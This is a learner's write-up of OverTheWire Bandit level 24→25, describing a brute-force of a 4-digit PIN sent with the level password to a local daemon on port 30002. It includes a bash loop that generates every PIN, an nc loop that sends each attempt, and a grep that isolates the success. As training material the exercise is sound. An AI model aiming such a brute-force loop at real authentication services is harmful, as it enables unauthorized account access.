OverTheWire Bandit – Level 24 → Level 25
1. Objective

The objective was to brute-force a 4-digit pin required by a daemon, alongside the current password, to retrieve the next one.

2. Reconnaissance

A service on port 30002 expected the current password and a pin on one line, with no other way to determine the pin.

3. Analysis and Discovery

I generated all 10,000 possible 4-digit pins and paired each with the current password.

for pin in $(seq -w 0 9999); do
  echo "<bandit24_password> $pin"
done > pins.txt
4. Investigation

I sent each line as a fresh connection (since the service closed after one attempt) and filtered the results for anything that didn't match the standard failure response.

while read -r line; do
  echo "$line" | nc -q1 localhost 30002
done < pins.txt > result.txt

grep -v "Wrong" result.txt
5. Tools Used
Kali Linux
Bash looping, nc, grep
6. Key Concepts Learned
Basic brute-force scripting.
The need for a fresh connection per attempt when a service doesn't persist across multiple submissions.
Filtering large output logs for anomalies.
7. Security Takeaway

A 4-digit numeric pin provides only 10,000 possibilities, trivial to brute-force without rate limiting or lockout mechanisms, a real-world argument for stronger authentication and throttling.

8. Conclusion

First hands-on brute-force exercise, reinforcing scripting fundamentals under constraints.
